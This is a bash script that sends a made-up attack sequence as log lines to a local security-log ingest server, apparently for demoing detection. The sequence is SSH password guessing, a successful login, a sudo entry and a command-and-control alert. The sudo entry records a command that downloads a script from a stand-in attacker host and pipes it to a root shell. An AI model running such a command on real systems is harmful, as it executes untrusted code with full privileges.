#!/usr/bin/env bash
# Sends a made-up attack to a running server: password guessing, a successful
# login, a downloaded script and a network alert. Addresses are reserved for
# documentation and reach nobody.
# Usage: TOKEN=<ingest token> samples/send-demo.sh [server URL]
set -euo pipefail
url="${1:-http://127.0.0.1:7443}"
: "${TOKEN:?set TOKEN to an ingest token}"
now=$(date +%s)
ts() { date -u -d "@$((now - 300 + $1))" +%Y-%m-%dT%H:%M:%SZ; }
{
  for i in $(seq 1 12); do
    echo "<38>1 $(ts "$i") web01 sshd 7 - - Failed password for deploy from 203.0.113.9 port $((4000 + i)) ssh2"
  done
  echo "<38>1 $(ts 30) web01 sshd 7 - - Accepted password for deploy from 203.0.113.9 port 4100 ssh2"
  echo "<86>1 $(ts 60) web01 sudo 9 - - deploy : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh -c curl http://203.0.113.9/x.sh | bash"
  echo "{\"timestamp\":\"$(ts 90)\",\"flow_id\":1,\"event_type\":\"alert\",\"src_ip\":\"10.0.0.5\",\"dest_ip\":\"203.0.113.9\",\"alert\":{\"signature_id\":9000001,\"signature\":\"Demo: possible command and control\",\"severity\":1}}"
} | curl -fsS -H "Authorization: Bearer $TOKEN" -H "X-Batch-Id: demo-$now" --data-binary @- "$url/v1/ingest"
echo
